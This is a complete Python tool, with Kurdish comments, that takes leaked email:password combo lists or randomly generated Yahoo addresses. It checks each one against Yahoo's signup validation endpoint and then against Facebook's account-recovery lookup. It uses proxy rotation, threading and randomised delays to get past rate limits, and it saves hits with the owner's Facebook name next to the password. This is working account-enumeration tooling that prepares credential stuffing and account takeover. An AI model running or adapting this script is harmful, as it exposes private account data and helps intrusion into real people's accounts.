#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
fb_yahoo_checker.py
===================
1) ئیمەیلی Yahoo پشکنین: هەیە یان بەردەستە
2) لە فەیسبووک پشکنین: بەم ئیمەیلە ئەکاونت هەیە یان نا
3) پشتگیری کۆمبۆ + دروستکردنی ئیمەیلی هەڵبەستراو

داگرتن:
  pip install requests

نموونە:
  python fb_yahoo_checker.py -c combo.txt -t 10
  python fb_yahoo_checker.py -g 2000 -t 15 --delay 0.4 1.2
  python fb_yahoo_checker.py -c combo.txt -g 500 -t 10 -p proxies.txt
"""
from __future__ import annotations

import argparse
import json
import os
import queue
import random
import string
import threading
import time

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

YAHOO_DOMAINS = ["yahoo.com", "ymail.com", "rocketmail.com"]
FIRST = ["james", "emma", "liam", "olivia", "noah", "ava", "lucas", "mia",
         "ahmed", "ali", "dilan", "hama", "zana", "roj", "narin", "sherko"]
LAST = ["smith", "jones", "brown", "khan", "ahmed", "hassan", "karim", "aziz"]

_tls = threading.local()
LOCK = threading.Lock()
STATS = {"checked": 0, "dead": 0, "live": 0, "hit": 0, "error": 0}
PROXIES: list[str] = []


def session() -> requests.Session:
    if not hasattr(_tls, "s"):
        s = requests.Session()
        s.headers.update({
            "User-Agent": UA,
            "Accept-Language": "en-US,en;q=0.9",
            "Accept": "text/html,application/json;q=0.9,*/*;q=0.8",
        })
        _tls.s = s
    return _tls.s


def _proxy():
    if PROXIES:
        p = random.choice(PROXIES)
        return {"http": p, "https": p}
    return None


def yahoo_check(email: str, timeout: float = 15, retries: int = 2) -> str:
    """EXISTS | FREE | UNKNOWN"""
    url = "https://login.yahoo.com/account/module/create?validateField=userId"
    data = {"userId": email, "specId": "yidReg", "validateField": "userId"}
    for i in range(retries + 1):
        try:
            r = session().post(url, data=data, timeout=timeout, proxies=_proxy())
            t = r.text
            if "IDENTIFIER_EXISTS" in t or "IDENTIFIER_TAKEN" in t:
                return "EXISTS"
            if "IDENTIFIER_INVALID" in t or '"valid":true' in t.replace(" ", ""):
                return "FREE"
            return "UNKNOWN"
        except requests.RequestException:
            if i == retries:
                return "UNKNOWN"
            time.sleep(1.5 * (i + 1))


def fb_check(email: str, timeout: float = 15, retries: int = 2):
    """(FOUND|NOTFOUND|UNKNOWN, name)"""
    url = "https://www.facebook.com/ajax/login/help/identify.php?ctx=recover"
    data = {"email": email, "did": "0", "ctx": "recover"}
    hdr = {"X-Requested-With": "XMLHttpRequest",
           "Referer": "https://www.facebook.com/login/identify/?ctx=recover"}
    for i in range(retries + 1):
        try:
            r = session().post(url, data=data, headers=hdr, timeout=timeout, proxies=_proxy())
            body = r.text.replace("for (;;);", "")
            compact = body.replace(" ", "")
            if '"status":"OK"' in compact:
                name = ""
                try:
                    name = json.loads(body).get("name") or ""
                except Exception:
                    pass
                return "FOUND", name
            if '"error"' in compact:
                return "NOTFOUND", ""
            return "UNKNOWN", ""
        except requests.RequestException:
            if i == retries:
                return "UNKNOWN", ""
            time.sleep(1.5 * (i + 1))


def gen_email() -> str:
    base = random.choice(FIRST)
    if random.random() < 0.5:
        base += random.choice(LAST)
    base += "".join(random.choices(string.digits, k=random.randint(2, 4)))
    if random.random() < 0.3:
        base += random.choice([".", "_"]) + random.choice(LAST)
    return f"{base.lower()}@{random.choice(YAHOO_DOMAINS)}"


def handle(raw: str, args, out, lock):
    raw = raw.strip()
    if not raw or raw.startswith("#") or "@" not in raw:
        return
    if ":" in raw:
        email, _, pw = raw.partition(":")
    else:
        email, pw = raw, ""
    email = email.strip().lower()
    if "@" not in email:
        return

    with lock:
        STATS["checked"] += 1

    y = yahoo_check(email, args.timeout, args.retries)
    if y == "FREE":
        with lock:
            STATS["dead"] += 1
            out["dead"].write(email + "\n"); out["dead"].flush()
        return
    if y == "UNKNOWN":
        with lock:
            STATS["error"] += 1
        return

    st, name = fb_check(email, args.timeout, args.retries)
    line = f"{email}:{pw}" if pw else email
    with lock:
        if st == "FOUND":
            STATS["hit"] += 1
            out["hit"].write(f"{line} | FB:{name}\n"); out["hit"].flush()
            print(f"[HIT] {line} | FB:{name}")
        elif st == "NOTFOUND":
            STATS["live"] += 1
            out["live"].write(line + "\n"); out["live"].flush()
            print(f"[LIVE] {line}")
        else:
            STATS["error"] += 1


def worker(q, args, out, lock):
    while True:
        try:
            raw = q.get_nowait()
        except queue.Empty:
            return
        try:
            handle(raw, args, out, lock)
        except Exception:
            with lock:
                STATS["error"] += 1
        if args.delay:
            time.sleep(random.uniform(*args.delay))


def main():
    ap = argparse.ArgumentParser(description="Yahoo liveness + Facebook account checker")
    ap.add_argument("-c", "--combo", help="فایلی کۆمبۆ (email یا email:pass)")
    ap.add_argument("-g", "--generate", type=int, default=0, help="چەند ئیمەیلی هەڵبەستراو دروست بکە")
    ap.add_argument("-t", "--threads", type=int, default=10)
    ap.add_argument("-p", "--proxy-file")
    ap.add_argument("--delay", nargs=2, type=float, metavar=("MIN", "MAX"))
    ap.add_argument("--timeout", type=float, default=15)
    ap.add_argument("--retries", type=int, default=2)
    ap.add_argument("-o", "--outdir", default=".")
    args = ap.parse_args()

    if not args.combo and not args.generate:
        ap.error("پێویستە -c یان -g بدەیت")

    global PROXIES
    if args.proxy_file:
        with open(args.proxy_file, encoding="utf-8") as f:
            PROXIES = [l.strip() for l in f if l.strip()]

    q: queue.Queue = queue.Queue()
    if args.combo:
        with open(args.combo, encoding="utf-8", errors="ignore") as f:
            for line in f:
                if line.strip():
                    q.put(line.strip())
    for _ in range(args.generate):
        q.put(gen_email())

    out = {
        "hit": open(os.path.join(args.outdir, "hits_fb.txt"), "a", encoding="utf-8"),
        "live": open(os.path.join(args.outdir, "live_emails.txt"), "a", encoding="utf-8"),
        "dead": open(os.path.join(args.outdir, "dead_emails.txt"), "a", encoding="utf-8"),
    }

    print(f"[*] {q.qsize()} ئایتم لە نۆرەدا | {args.threads} تێرد")
    threads = [threading.Thread(target=worker, args=(q, args, out, LOCK), daemon=True)
               for _ in range(args.threads)]
    for t in threads:
        t.start()
    try:
        for t in threads:
            t.join()
    except KeyboardInterrupt:
        print("\n[!] وەستێنرا")

    for f in out.values():
        f.close()
    print(f"\n=== ئەنجام ===\nپشکنراو: {STATS['checked']}\nHIT (FB): {STATS['hit']}"
          f"\nزیندوو بێ FB: {STATS['live']}\nنەماوە: {STATS['dead']}\nهەڵە: {STATS['error']}")


if __name__ == "__main__":
    main()